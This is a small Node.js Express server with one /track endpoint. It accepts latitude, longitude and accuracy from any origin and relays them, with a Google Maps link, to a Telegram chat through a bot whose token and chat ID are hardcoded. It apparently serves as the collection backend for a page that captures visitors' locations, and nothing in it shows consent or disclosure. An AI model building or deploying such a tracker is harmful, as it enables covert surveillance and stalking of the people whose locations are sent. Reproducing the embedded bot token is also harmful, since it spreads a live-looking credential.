const express = require('express');
const app = express();
app.use(express.json());

app.use((req, res, next) => {
	res.setHeader('Access-Control-Allow-Origin', '*');
	res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
	if (req.method === 'OPTIONS') return res.sendStatus(200);
	next();
});

const BOT_TOKEN = "9213145578:AAF7lW-fCj1H7EKgqblgHjdK3bIukZV_3u0";
const CHAT_ID = "5598451522";

app.post('/track', async (req, res) => {
	const { lat, lng, acc } = req.body;
	
	await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendLocation`, {
		method: 'POST',
		headers: { 'Content-Type': 'application/json' },
		body: JSON.stringify({
			chat_id: CHAT_ID,
			latitude: lat,
			longitude: lng,
			horizontal_accuracy: acc,
			reply_markup: {
				keyboard: [[
					{ text: "📍 Ver en Google Maps", url: `https://maps.google.com/?q=${lat},${lng}` }
				]],
				resize_keyboard: true
			}
		})
	});
	
	res.send('ok');
});

app.listen(process.env.PORT || 3000, () => console.log('listening'));
